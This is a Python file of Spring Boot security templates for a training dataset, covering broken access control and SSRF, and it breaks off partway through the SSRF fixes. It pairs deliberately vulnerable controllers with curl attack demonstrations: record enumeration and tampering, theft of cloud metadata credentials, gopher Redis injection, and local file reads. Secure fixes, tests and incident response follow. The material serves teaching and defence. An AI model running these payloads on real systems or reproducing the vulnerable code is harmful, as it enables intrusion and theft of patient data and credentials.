#!/usr/bin/env python3
"""
Complete Spring Boot Security Code Templates - Part 4
Categories 7-10: Broken Access Control, SSRF, Security Misconfiguration, API Abuse

Author: Scott Thornton, perfecXion.ai
Date: February 5, 2026
Purpose: Complete vulnerable + secure (3-tier) code templates for SecureCode dataset
"""

# =============================================================================
# CATEGORY 7: Broken Access Control (Direct Object Reference)
# CVE: CVE-2022-22978 (Spring Security RegexMatcher bypass)
# OWASP: A01:2021 - Broken Access Control
# =============================================================================

BROKEN_ACCESS_CONTROL_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: Direct object reference without permission checking
package com.example.medical;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import org.springframework.security.core.Authentication;
import java.util.*;

@RestController
@RequestMapping("/api/medical")
public class MedicalRecordsController {

    private final MedicalRecordRepository repository;

    public MedicalRecordsController(MedicalRecordRepository repository) {
        this.repository = repository;
    }

    // VULNERABLE: Returns any record by ID without checking ownership
    @GetMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> getRecord(@PathVariable Long id) {
        // DANGEROUS: No check if current user owns this record
        // Attacker can enumerate IDs to access all patient records
        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        return ResponseEntity.ok(record);
    }

    // VULNERABLE: Updates any record without permission check
    @PutMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> updateRecord(
        @PathVariable Long id,
        @RequestBody MedicalRecordUpdate update
    ) {
        // VULNERABLE: Anyone can update any record
        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        record.setDiagnosis(update.getDiagnosis());
        record.setTreatment(update.getTreatment());

        repository.save(record);
        return ResponseEntity.ok(record);
    }

    // VULNERABLE: Deletes any record without authorization
    @DeleteMapping("/records/{id}")
    public ResponseEntity<?> deleteRecord(@PathVariable Long id) {
        // DANGEROUS: No check if user is authorized to delete
        repository.deleteById(id);
        return ResponseEntity.ok("Record deleted");
    }

    // VULNERABLE: Returns all users without role checking
    @GetMapping("/admin/users")
    public ResponseEntity<List<User>> getAllUsers() {
        // VULNERABLE: No check if current user is admin
        // Any authenticated user can access all user data
        List<User> users = userRepository.findAll();
        return ResponseEntity.ok(users);
    }

    // VULNERABLE: Mass assignment without field filtering
    @PostMapping("/records")
    public ResponseEntity<MedicalRecord> createRecord(
        @RequestBody MedicalRecord record,
        Authentication auth
    ) {
        // VULNERABLE: Attacker can set any field including privileged ones
        // e.g., record.setApprovedBy("Dr. Admin")
        record.setCreatedBy(auth.getName());
        repository.save(record);
        return ResponseEntity.ok(record);
    }
}

@Entity
class MedicalRecord {
    @Id
    @GeneratedValue
    private Long id;
    private Long patientId;
    private String diagnosis;
    private String treatment;
    private String approvedBy;  // Privileged field
    private String createdBy;

    // Getters/setters expose all fields for mass assignment
    public Long getId() { return id; }
    public void setId(Long id) { this.id = id; }
    public Long getPatientId() { return patientId; }
    public void setPatientId(Long patientId) { this.patientId = patientId; }
    public String getDiagnosis() { return diagnosis; }
    public void setDiagnosis(String diagnosis) { this.diagnosis = diagnosis; }
    public String getTreatment() { return treatment; }
    public void setTreatment(String treatment) { this.treatment = treatment; }
    public String getApprovedBy() { return approvedBy; }
    public void setApprovedBy(String approvedBy) { this.approvedBy = approvedBy; }
    public String getCreatedBy() { return createdBy; }
    public void setCreatedBy(String createdBy) { this.createdBy = createdBy; }
}
```

### Attack Demonstration

**Step 1: Enumerate patient records via IDOR**
```bash
# Victim's medical record ID: 12345
# Attacker discovers by incrementing IDs

for id in {12340..12350}; do
  curl -H "Authorization: Bearer attacker_token" \
    "http://hospital.com/api/medical/records/$id"
done

# Response includes victim's sensitive medical data:
# {
#   "id": 12345,
#   "patientId": 67890,
#   "diagnosis": "HIV positive",
#   "treatment": "Antiretroviral therapy",
#   "approvedBy": "Dr. Smith"
# }
```

**Step 2: Modify victim's medical records**
```bash
# Attacker changes victim's diagnosis
curl -X PUT "http://hospital.com/api/medical/records/12345" \
  -H "Authorization: Bearer attacker_token" \
  -H "Content-Type: application/json" \
  -d '{
    "diagnosis": "No medical conditions",
    "treatment": "None required"
  }'

# Result: Victim's legitimate medical history erased
# Could result in incorrect treatment and patient harm
```

**Step 3: Access admin endpoints without authorization**
```bash
# Regular user accesses admin-only endpoint
curl -H "Authorization: Bearer regular_user_token" \
  "http://hospital.com/api/admin/users"

# Response: All user accounts with PII
# [
#   {"id": 1, "username": "admin", "email": "admin@hospital.com", "ssn": "123-45-6789"},
#   {"id": 2, "username": "dr.smith", "email": "smith@hospital.com", "ssn": "234-56-7890"},
#   ...
# ]
```

**Step 4: Mass assignment privilege escalation**
```bash
# Attacker creates record with privileged field
curl -X POST "http://hospital.com/api/medical/records" \
  -H "Authorization: Bearer attacker_token" \
  -H "Content-Type: application/json" \
  -d '{
    "patientId": 99999,
    "diagnosis": "Test diagnosis",
    "treatment": "Test treatment",
    "approvedBy": "Dr. Chief Medical Officer"
  }'

# Result: Attacker creates record that appears officially approved
# Bypasses approval workflow via mass assignment
```

**Impact:**
- HIPAA violation: Unauthorized access to protected health information
- Patient safety risk: Medical records altered without authorization
- Privacy breach: Sensitive diagnoses exposed (HIV status, mental health, etc.)
- Compliance penalties: Up to $50,000 per violation under HIPAA
- Reputation damage: Loss of patient trust, regulatory scrutiny
'''

BROKEN_ACCESS_CONTROL_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Add ownership validation before returning sensitive resources**

```java
// SECURE: Permission checks before returning resources
package com.example.medical;

import org.springframework.security.access.prepost.PreAuthorize;
import org.springframework.security.core.Authentication;
import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import org.springframework.http.HttpStatus;
import jakarta.validation.Valid;
import java.util.*;

@RestController
@RequestMapping("/api/medical")
public class SecureMedicalRecordsController {

    private final MedicalRecordRepository repository;
    private final SecurityService securityService;

    public SecureMedicalRecordsController(
        MedicalRecordRepository repository,
        SecurityService securityService
    ) {
        this.repository = repository;
        this.securityService = securityService;
    }

    // SECURE: Ownership validation before returning record
    @GetMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> getRecord(
        @PathVariable Long id,
        Authentication auth
    ) {
        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        // SECURE: Verify current user owns this record
        Long currentUserId = getCurrentUserId(auth);
        if (!record.getPatientId().equals(currentUserId)) {
            // Log unauthorized access attempt
            securityService.logUnauthorizedAccess(
                auth.getName(),
                "medical_record",
                id
            );
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        return ResponseEntity.ok(record);
    }

    // SECURE: Ownership check before update
    @PutMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> updateRecord(
        @PathVariable Long id,
        @Valid @RequestBody MedicalRecordUpdateDTO update,
        Authentication auth
    ) {
        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        // SECURE: Verify ownership
        Long currentUserId = getCurrentUserId(auth);
        if (!record.getPatientId().equals(currentUserId)) {
            securityService.logUnauthorizedAccess(
                auth.getName(),
                "medical_record_update",
                id
            );
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        // SECURE: Only update allowed fields (no mass assignment)
        record.setDiagnosis(update.getDiagnosis());
        record.setTreatment(update.getTreatment());
        // approvedBy field cannot be set by patient

        repository.save(record);
        return ResponseEntity.ok(record);
    }

    // SECURE: Admin-only endpoint with role check
    @PreAuthorize("hasRole('ADMIN')")
    @GetMapping("/admin/users")
    public ResponseEntity<List<UserDTO>> getAllUsers() {
        // SECURE: Spring Security blocks non-admin users
        List<User> users = userRepository.findAll();

        // Return DTO with filtered fields (no SSN)
        List<UserDTO> dtos = users.stream()
            .map(UserDTO::from)
            .toList();

        return ResponseEntity.ok(dtos);
    }

    // SECURE: Delete with ownership check
    @DeleteMapping("/records/{id}")
    public ResponseEntity<?> deleteRecord(
        @PathVariable Long id,
        Authentication auth
    ) {
        MedicalRecord record = repository.findById(id)
            .orElse(null);

        if (record == null) {
            return ResponseEntity.notFound().build();
        }

        // SECURE: Verify ownership before deletion
        Long currentUserId = getCurrentUserId(auth);
        if (!record.getPatientId().equals(currentUserId)) {
            securityService.logUnauthorizedAccess(
                auth.getName(),
                "medical_record_delete",
                id
            );
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        repository.deleteById(id);
        return ResponseEntity.ok("Record deleted");
    }

    private Long getCurrentUserId(Authentication auth) {
        // Extract user ID from authentication token
        UserPrincipal principal = (UserPrincipal) auth.getPrincipal();
        return principal.getUserId();
    }
}

// SECURE: DTO prevents mass assignment
class MedicalRecordUpdateDTO {
    @NotBlank
    @Size(max = 500)
    private String diagnosis;

    @NotBlank
    @Size(max = 1000)
    private String treatment;

    // No setter for privileged fields like approvedBy
    public String getDiagnosis() { return diagnosis; }
    public void setDiagnosis(String diagnosis) { this.diagnosis = diagnosis; }
    public String getTreatment() { return treatment; }
    public void setTreatment(String treatment) { this.treatment = treatment; }
}

// SECURE: DTO with filtered fields
class UserDTO {
    private Long id;
    private String username;
    private String email;
    // SSN field excluded from DTO

    public static UserDTO from(User user) {
        UserDTO dto = new UserDTO();
        dto.id = user.getId();
        dto.username = user.getUsername();
        dto.email = user.getEmail();
        return dto;
    }

    // Getters only
    public Long getId() { return id; }
    public String getUsername() { return username; }
    public String getEmail() { return email; }
}
```

### Tier 2: Essential Defenses (15 min)

**Implement comprehensive authorization framework**

```java
// SECURE: Centralized authorization service
package com.example.security;

import org.springframework.stereotype.Service;
import org.springframework.security.core.Authentication;
import java.util.*;

@Service
public class AuthorizationService {

    private final MedicalRecordRepository recordRepository;
    private final AuditLogService auditLog;

    public AuthorizationService(
        MedicalRecordRepository recordRepository,
        AuditLogService auditLog
    ) {
        this.recordRepository = recordRepository;
        this.auditLog = auditLog;
    }

    // Centralized authorization check for medical records
    public boolean canAccessRecord(Authentication auth, Long recordId) {
        MedicalRecord record = recordRepository.findById(recordId)
            .orElse(null);

        if (record == null) {
            return false;
        }

        Long currentUserId = getCurrentUserId(auth);

        // Check ownership
        if (record.getPatientId().equals(currentUserId)) {
            return true;
        }

        // Check if user is assigned healthcare provider
        if (hasRole(auth, "DOCTOR") && isAssignedProvider(currentUserId, recordId)) {
            return true;
        }

        // Check if user is admin with explicit access grant
        if (hasRole(auth, "ADMIN") && hasExplicitAccessGrant(currentUserId, recordId)) {
            auditLog.logAdminAccess(auth.getName(), recordId);
            return true;
        }

        // Log unauthorized access attempt
        auditLog.logUnauthorizedAccessAttempt(
            auth.getName(),
            recordId,
            "No permission to access this record"
        );

        return false;
    }

    public boolean canModifyRecord(Authentication auth, Long recordId) {
        // More restrictive: only owner or assigned doctor can modify
        MedicalRecord record = recordRepository.findById(recordId).orElse(null);
        if (record == null) return false;

        Long currentUserId = getCurrentUserId(auth);

        if (record.getPatientId().equals(currentUserId)) {
            return true;
        }

        if (hasRole(auth, "DOCTOR") && isAssignedProvider(currentUserId, recordId)) {
            return true;
        }

        auditLog.logUnauthorizedAccessAttempt(
            auth.getName(),
            recordId,
            "No permission to modify this record"
        );

        return false;
    }

    public boolean canDeleteRecord(Authentication auth, Long recordId) {
        // Most restrictive: only owner or admin can delete
        MedicalRecord record = recordRepository.findById(recordId).orElse(null);
        if (record == null) return false;

        Long currentUserId = getCurrentUserId(auth);

        if (record.getPatientId().equals(currentUserId)) {
            auditLog.logRecordDeletion(auth.getName(), recordId, "Owner deletion");
            return true;
        }

        if (hasRole(auth, "ADMIN")) {
            auditLog.logRecordDeletion(auth.getName(), recordId, "Admin deletion");
            return true;
        }

        auditLog.logUnauthorizedAccessAttempt(
            auth.getName(),
            recordId,
            "No permission to delete this record"
        );

        return false;
    }

    private boolean hasRole(Authentication auth, String role) {
        return auth.getAuthorities().stream()
            .anyMatch(a -> a.getAuthority().equals("ROLE_" + role));
    }

    private boolean isAssignedProvider(Long providerId, Long recordId) {
        // Check provider_assignments table
        return providerAssignmentRepository
            .existsByProviderIdAndRecordId(providerId, recordId);
    }

    private boolean hasExplicitAccessGrant(Long userId, Long recordId) {
        // Check access_grants table for explicit permissions
        return accessGrantRepository
            .existsByUserIdAndRecordIdAndExpiresAtAfter(userId, recordId, Instant.now());
    }

    private Long getCurrentUserId(Authentication auth) {
        UserPrincipal principal = (UserPrincipal) auth.getPrincipal();
        return principal.getUserId();
    }
}
```

**Secure controller using authorization service**
```java
@RestController
@RequestMapping("/api/medical")
public class SecureController {

    private final AuthorizationService authService;
    private final MedicalRecordRepository repository;

    @GetMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> getRecord(
        @PathVariable Long id,
        Authentication auth
    ) {
        // Centralized authorization check
        if (!authService.canAccessRecord(auth, id)) {
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        return ResponseEntity.ok(record);
    }

    @PutMapping("/records/{id}")
    public ResponseEntity<MedicalRecord> updateRecord(
        @PathVariable Long id,
        @Valid @RequestBody MedicalRecordUpdateDTO update,
        Authentication auth
    ) {
        if (!authService.canModifyRecord(auth, id)) {
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        MedicalRecord record = repository.findById(id)
            .orElseThrow(() -> new RuntimeException("Record not found"));

        record.setDiagnosis(update.getDiagnosis());
        record.setTreatment(update.getTreatment());

        repository.save(record);
        return ResponseEntity.ok(record);
    }

    @DeleteMapping("/records/{id}")
    public ResponseEntity<?> deleteRecord(
        @PathVariable Long id,
        Authentication auth
    ) {
        if (!authService.canDeleteRecord(auth, id)) {
            return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
        }

        repository.deleteById(id);
        return ResponseEntity.ok("Record deleted");
    }
}
```

### Tier 3: Production Hardening (30 min)

**Comprehensive access control monitoring and audit trail**

```java
// SECURE: Access control monitoring and anomaly detection
package com.example.security;

import io.micrometer.core.instrument.*;
import org.springframework.stereotype.Service;
import java.time.Instant;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

@Service
public class AccessControlMonitor {

    private final MeterRegistry meterRegistry;
    private final Counter authzFailures;
    private final Counter authzSuccess;
    private final Map<String, List<AccessAttempt>> userAccessHistory;

    // Anomaly detection thresholds
    private static final int MAX_FAILURES_PER_WINDOW = 10;
    private static final long WINDOW_SECONDS = 300; // 5 minutes
    private static final int SUSPICIOUS_ENUMERATION_THRESHOLD = 20;

    public AccessControlMonitor(MeterRegistry meterRegistry) {
        this.meterRegistry = meterRegistry;
        this.authzFailures = Counter.builder("security.authz.failures")
            .description("Authorization failures")
            .register(meterRegistry);
        this.authzSuccess = Counter.builder("security.authz.success")
            .description("Successful authorization checks")
            .register(meterRegistry);
        this.userAccessHistory = new ConcurrentHashMap<>();
    }

    public void recordAccessAttempt(AccessAttempt attempt) {
        if (attempt.isAuthorized()) {
            authzSuccess.increment();
        } else {
            authzFailures.increment();
        }

        // Track per-user access patterns
        userAccessHistory.computeIfAbsent(attempt.getUsername(), k -> new ArrayList<>())
            .add(attempt);

        // Detect anomalies
        detectAnomalies(attempt);
    }

    private void detectAnomalies(AccessAttempt attempt) {
        if (!attempt.isAuthorized()) {
            // Check for rapid enumeration attacks
            if (isEnumerationAttack(attempt.getUsername())) {
                logCriticalEvent(
                    "IDOR enumeration attack detected",
                    attempt.getUsername(),
                    attempt.getResourceId()
                );
            }

            // Check for repeated failures
            if (hasExcessiveFailures(attempt.getUsername())) {
                logCriticalEvent(
                    "Excessive authorization failures",
                    attempt.getUsername(),
                    null
                );
            }
        }

        // Detect privilege escalation attempts
        if (isPotentialPrivilegeEscalation(attempt)) {
            logCriticalEvent(
                "Potential privilege escalation attempt",
                attempt.getUsername(),
                attempt.getResourceId()
            );
        }
    }

    private boolean isEnumerationAttack(String username) {
        List<AccessAttempt> attempts = userAccessHistory.get(username);
        if (attempts == null || attempts.size() < SUSPICIOUS_ENUMERATION_THRESHOLD) {
            return false;
        }

        // Count sequential resource ID accesses within time window
        Instant cutoff = Instant.now().minusSeconds(WINDOW_SECONDS);
        long recentAttempts = attempts.stream()
            .filter(a -> a.getTimestamp().isAfter(cutoff))
            .filter(a -> !a.isAuthorized())
            .count();

        return recentAttempts >= SUSPICIOUS_ENUMERATION_THRESHOLD;
    }

    private boolean hasExcessiveFailures(String username) {
        List<AccessAttempt> attempts = userAccessHistory.get(username);
        if (attempts == null) return false;

        Instant cutoff = Instant.now().minusSeconds(WINDOW_SECONDS);
        long failureCount = attempts.stream()
            .filter(a -> a.getTimestamp().isAfter(cutoff))
            .filter(a -> !a.isAuthorized())
            .count();

        return failureCount >= MAX_FAILURES_PER_WINDOW;
    }

    private boolean isPotentialPrivilegeEscalation(AccessAttempt attempt) {
        // Check if user with low privileges is accessing high-privilege resources
        if (attempt.getResourceType().equals("admin_endpoint") &&
            !attempt.getUserRoles().contains("ADMIN") &&
            !attempt.isAuthorized()) {
            return true;
        }

        return false;
    }

    private void logCriticalEvent(String event, String username, Long resourceId) {
        System.err.println(String.format(
            "[CRITICAL] %s | User: %s | Resource: %s | Timestamp: %s",
            event,
            username,
            resourceId != null ? resourceId.toString() : "N/A",
            Instant.now()
        ));
    }

    public Map<String, AccessAnalytics> getAccessAnalytics() {
        Map<String, AccessAnalytics> analytics = new HashMap<>();

        for (Map.Entry<String, List<AccessAttempt>> entry : userAccessHistory.entrySet()) {
            String username = entry.getKey();
            List<AccessAttempt> attempts = entry.getValue();

            Instant cutoff = Instant.now().minusSeconds(WINDOW_SECONDS);
            List<AccessAttempt> recentAttempts = attempts.stream()
                .filter(a -> a.getTimestamp().isAfter(cutoff))
                .toList();

            long successes = recentAttempts.stream().filter(AccessAttempt::isAuthorized).count();
            long failures = recentAttempts.stream().filter(a -> !a.isAuthorized()).count();

            analytics.put(username, new AccessAnalytics(username, successes, failures));
        }

        return analytics;
    }

    // Data classes
    public static class AccessAttempt {
        private final String username;
        private final Set<String> userRoles;
        private final Long resourceId;
        private final String resourceType;
        private final String operation;
        private final boolean authorized;
        private final Instant timestamp;

        public AccessAttempt(
            String username,
            Set<String> userRoles,
            Long resourceId,
            String resourceType,
            String operation,
            boolean authorized
        ) {
            this.username = username;
            this.userRoles = userRoles;
            this.resourceId = resourceId;
            this.resourceType = resourceType;
            this.operation = operation;
            this.authorized = authorized;
            this.timestamp = Instant.now();
        }

        public String getUsername() { return username; }
        public Set<String> getUserRoles() { return userRoles; }
        public Long getResourceId() { return resourceId; }
        public String getResourceType() { return resourceType; }
        public String getOperation() { return operation; }
        public boolean isAuthorized() { return authorized; }
        public Instant getTimestamp() { return timestamp; }
    }

    public static class AccessAnalytics {
        private final String username;
        private final long successCount;
        private final long failureCount;

        public AccessAnalytics(String username, long successCount, long failureCount) {
            this.username = username;
            this.successCount = successCount;
            this.failureCount = failureCount;
        }

        public String getUsername() { return username; }
        public long getSuccessCount() { return successCount; }
        public long getFailureCount() { return failureCount; }
        public double getFailureRate() {
            long total = successCount + failureCount;
            return total > 0 ? (double) failureCount / total : 0.0;
        }
    }
}
```

**Tests**
```java
package com.example.security;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.web.servlet.MockMvc;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;

@SpringBootTest
@AutoConfigureMockMvc
class BrokenAccessControlProtectionTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    @WithMockUser(username = "user1", roles = {"USER"})
    void testCannotAccessOtherUsersRecords() throws Exception {
        // Attempt to access another user's record
        mockMvc.perform(get("/api/medical/records/999"))
            .andExpect(status().isForbidden());
    }

    @Test
    @WithMockUser(username = "user1", roles = {"USER"})
    void testCanAccessOwnRecords() throws Exception {
        // Access own record (patientId matches userId)
        mockMvc.perform(get("/api/medical/records/1"))
            .andExpect(status().isOk());
    }

    @Test
    @WithMockUser(username = "regular_user", roles = {"USER"})
    void testRegularUserCannotAccessAdminEndpoints() throws Exception {
        mockMvc.perform(get("/api/admin/users"))
            .andExpect(status().isForbidden());
    }

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN"})
    void testAdminCanAccessAdminEndpoints() throws Exception {
        mockMvc.perform(get("/api/admin/users"))
            .andExpect(status().isOk());
    }

    @Test
    @WithMockUser(username = "user1", roles = {"USER"})
    void testMassAssignmentPrevented() throws Exception {
        // Attempt to set privileged field via mass assignment
        mockMvc.perform(post("/api/medical/records")
            .contentType("application/json")
            .content("{\"diagnosis\":\"Test\",\"approvedBy\":\"Dr. Fake\"}"))
            .andExpect(status().isBadRequest()); // DTO validation fails
    }

    @Test
    void testEnumerationAttackDetected() throws Exception {
        // Simulate rapid IDOR enumeration
        for (int i = 1; i <= 25; i++) {
            mockMvc.perform(get("/api/medical/records/" + i));
        }

        // Should trigger anomaly detection and logging
        // Verify security log contains "IDOR enumeration attack detected"
    }
}
```

**Incident Response Procedures**

```markdown
# Broken Access Control Incident Response

## Detection Indicators

**Log Patterns:**
```
[SECURITY] Unauthorized access attempt | User: attacker | Resource: medical_record | ID: 12345
[CRITICAL] IDOR enumeration attack detected | User: attacker
[CRITICAL] Excessive authorization failures | User: attacker
[CRITICAL] Potential privilege escalation attempt | User: regular_user | Resource: admin_endpoint
```

**Application Metrics:**
- Spike in authz.failures counter
- Unusual access patterns (sequential ID access)
- Cross-user resource access attempts

## Immediate Actions (First 15 Minutes)

1. **Verify if unauthorized access occurred:**
```bash
# Check audit logs for successful unauthorized access
grep "Unauthorized access attempt" /var/log/app/security.log | grep -v "403"

# Identify affected records
SELECT record_id, accessed_by, accessed_at
FROM audit_log
WHERE accessed_by != owner_id
AND accessed_at > NOW() - INTERVAL '1 hour';
```

2. **Contain the breach:**
```bash
# Suspend attacker's account
UPDATE users SET account_status = 'SUSPENDED'
WHERE username = 'attacker';

# Revoke active sessions
DELETE FROM sessions WHERE username = 'attacker';

# Block attacker IP
iptables -A INPUT -s <ATTACKER_IP> -j DROP
```

3. **Assess data exposure:**
```bash
# List all records accessed by attacker
SELECT DISTINCT record_id, patient_id
FROM audit_log
WHERE accessed_by = 'attacker'
ORDER BY accessed_at;

# Identify sensitive records accessed
SELECT r.id, r.patient_id, r.diagnosis
FROM medical_records r
JOIN audit_log a ON r.id = a.record_id
WHERE a.accessed_by = 'attacker'
AND r.diagnosis IN ('HIV', 'Cancer', 'Mental Health');
```

## Investigation (Next 4 Hours)

1. **Determine attack scope:**
```bash
# Count records accessed
SELECT accessed_by, COUNT(DISTINCT record_id) as records_accessed
FROM audit_log
WHERE accessed_at > NOW() - INTERVAL '24 hours'
GROUP BY accessed_by
HAVING COUNT(DISTINCT record_id) > 100;

# Check for data exfiltration
grep "GET /api/medical/records" /var/log/nginx/access.log | \
  grep "attacker_ip" | wc -l
```

2. **Analyze attack pattern:**
```bash
# Look for sequential ID enumeration
grep "attacker" /var/log/app/security.log | \
  grep -oP "Resource: medical_record | ID: \K\d+" | \
  sort -n | uniq

# Check if attacker modified any records
SELECT * FROM audit_log
WHERE accessed_by = 'attacker'
AND operation IN ('UPDATE', 'DELETE');
```

3. **Identify affected patients:**
```bash
# Generate list of affected patients for HIPAA breach notification
SELECT DISTINCT p.id, p.name, p.email, p.phone
FROM patients p
JOIN medical_records r ON p.id = r.patient_id
JOIN audit_log a ON r.id = a.record_id
WHERE a.accessed_by = 'attacker';
```

## Remediation

1. **Deploy fixes immediately:**
- Implement all Tier 1 fixes (ownership validation)
- Deploy AuthorizationService for centralized checks
- Enable access control monitoring

2. **Verify remediation:**
```bash
# Test IDOR protection
curl -H "Authorization: Bearer user1_token" \
  http://localhost:8080/api/medical/records/999
# Should return 403 Forbidden

# Test admin endpoint protection
curl -H "Authorization: Bearer regular_user_token" \
  http://localhost:8080/api/admin/users
# Should return 403 Forbidden
```

3. **Compliance response:**
```bash
# HIPAA breach notification required if:
# - 500+ patients affected, OR
# - Sensitive diagnoses (HIV, mental health, substance abuse)

# Generate breach notification report
python3 generate_hipaa_breach_report.py \
  --attacker attacker \
  --start-time "2026-02-05 10:00" \
  --end-time "2026-02-05 12:00"
```

## Post-Incident Hardening

1. Implement all Tier 3 defenses (comprehensive monitoring)
2. Enable real-time alerting for IDOR attempts
3. Implement rate limiting on record access endpoints
4. Conduct security audit of all authorization checks
5. Implement automated testing for authorization logic
6. Train development team on secure access control patterns
```
'''

# =============================================================================
# CATEGORY 8: SSRF (Server-Side Request Forgery)
# CVE: CWE-918 (SSRF)
# OWASP: A10:2021 - SSRF
# =============================================================================

SSRF_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: User-controlled URLs in HTTP client without validation
package com.example.webhook;

import org.springframework.web.bind.annotation.*;
import org.springframework.web.client.RestTemplate;
import org.springframework.http.*;
import java.util.*;

@RestController
@RequestMapping("/api/webhooks")
public class WebhookController {

    private final RestTemplate restTemplate = new RestTemplate();

    // VULNERABLE: User controls destination URL without validation
    @PostMapping("/notify")
    public ResponseEntity<String> sendWebhook(
        @RequestParam String url,
        @RequestBody Map<String, Object> payload
    ) {
        try {
            // DANGEROUS: No validation of target URL
            // Attacker can target internal services, cloud metadata, or local files
            HttpHeaders headers = new HttpHeaders();
            headers.setContentType(MediaType.APPLICATION_JSON);

            HttpEntity<Map<String, Object>> request = new HttpEntity<>(payload, headers);

            ResponseEntity<String> response = restTemplate.postForEntity(
                url,  // User-controlled URL - NO VALIDATION
                request,
                String.class
            );

            return ResponseEntity.ok("Webhook sent: " + response.getStatusCode());

        } catch (Exception e) {
            // VULNERABLE: Exception message may leak internal info
            return ResponseEntity.internalServerError()
                .body("Error: " + e.getMessage());
        }
    }

    // VULNERABLE: Fetch external resource without URL validation
    @GetMapping("/preview")
    public ResponseEntity<String> previewUrl(@RequestParam String url) {
        try {
            // DANGEROUS: Attacker can read internal services
            // Or access cloud metadata APIs
            String content = restTemplate.getForObject(url, String.class);
            return ResponseEntity.ok(content);

        } catch (Exception e) {
            return ResponseEntity.internalServerError()
                .body("Error fetching URL: " + e.getMessage());
        }
    }

    // VULNERABLE: URL redirect without validation
    @GetMapping("/redirect")
    public ResponseEntity<?> handleRedirect(@RequestParam String target) {
        // VULNERABLE: Open redirect + SSRF potential
        HttpHeaders headers = new HttpHeaders();
        headers.setLocation(java.net.URI.create(target));
        return new ResponseEntity<>(headers, HttpStatus.FOUND);
    }

    // VULNERABLE: Image proxy without validation
    @GetMapping("/image-proxy")
    public ResponseEntity<byte[]> proxyImage(@RequestParam String imageUrl) {
        try {
            // DANGEROUS: Fetch any URL including internal resources
            byte[] imageData = restTemplate.getForObject(imageUrl, byte[].class);

            HttpHeaders headers = new HttpHeaders();
            headers.setContentType(MediaType.IMAGE_PNG);

            return new ResponseEntity<>(imageData, headers, HttpStatus.OK);

        } catch (Exception e) {
            return ResponseEntity.internalServerError().build();
        }
    }
}
```

### Attack Demonstration

**Step 1: Access cloud metadata API**
```bash
# AWS EC2 instance metadata
curl 'http://vulnerable-app.com/api/webhooks/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role'

# Response includes AWS credentials:
# {
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "...",
#   "Expiration": "2026-02-05T..."
# }

# Attacker now has AWS credentials for lateral movement
```

**Step 2: Scan internal network**
```bash
# Enumerate internal services
for port in 22 80 443 3306 5432 6379 8080 9200; do
  curl "http://vulnerable-app.com/api/webhooks/preview?url=http://192.168.1.10:$port"
done

# Discover running services:
# Port 3306: MySQL
# Port 6379: Redis
# Port 9200: Elasticsearch

# Access internal admin panel
curl 'http://vulnerable-app.com/api/webhooks/preview?url=http://192.168.1.10:8080/admin'

# Response: Internal admin interface HTML
```

**Step 3: Exploit internal services**
```bash
# Access unsecured Redis
curl 'http://vulnerable-app.com/api/webhooks/preview?url=http://192.168.1.10:6379'

# Execute Redis commands via SSRF
curl 'http://vulnerable-app.com/api/webhooks/preview?url=gopher://192.168.1.10:6379/_*3%0d%0a$3%0d%0aset%0d%0a$8%0d%0abackdoor%0d%0a$6%0d%0amalicious'

# Access internal Elasticsearch
curl 'http://vulnerable-app.com/api/webhooks/preview?url=http://192.168.1.10:9200/_search?pretty'

# Response: All Elasticsearch documents including sensitive data
```

**Step 4: Read local files**
```bash
# Read /etc/passwd via file:// protocol
curl 'http://vulnerable-app.com/api/webhooks/preview?url=file:///etc/passwd'

# Access application secrets
curl 'http://vulnerable-app.com/api/webhooks/preview?url=file:///opt/app/config/application.properties'

# Response includes:
# database.password=SuperSecret123
# api.key=sk-1234567890abcdef
```

**Step 5: Port scanning and service fingerprinting**
```bash
# Scan entire internal subnet
for ip in {1..254}; do
  curl -w "%{http_code}\n" "http://vulnerable-app.com/api/webhooks/preview?url=http://192.168.1.$ip:80" &
done

# Identify live hosts based on response times and status codes
```

**Impact:**
- Cloud credential theft enabling full account compromise
- Access to internal services (databases, caches, admin panels)
- Internal network reconnaissance and mapping
- Data exfiltration from internal systems
- Potential RCE via internal service exploitation
- AWS/GCP/Azure bill manipulation via metadata API access
'''

SSRF_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Validate URLs with allowlist and block private IP ranges**

```java
// SECURE: URL validation with private IP blocking
package com.example.webhook;

import org.springframework.web.bind.annotation.*;
import org.springframework.web.client.RestTemplate;
import org.springframework.http.*;
import jakarta.validation.constraints.Pattern;
import java.net.*;
import java.util.*;

@RestController
@RequestMapping("/api/webhooks")
public class SecureWebhookController {

    private final RestTemplate restTemplate;
    private final URLValidator urlValidator;

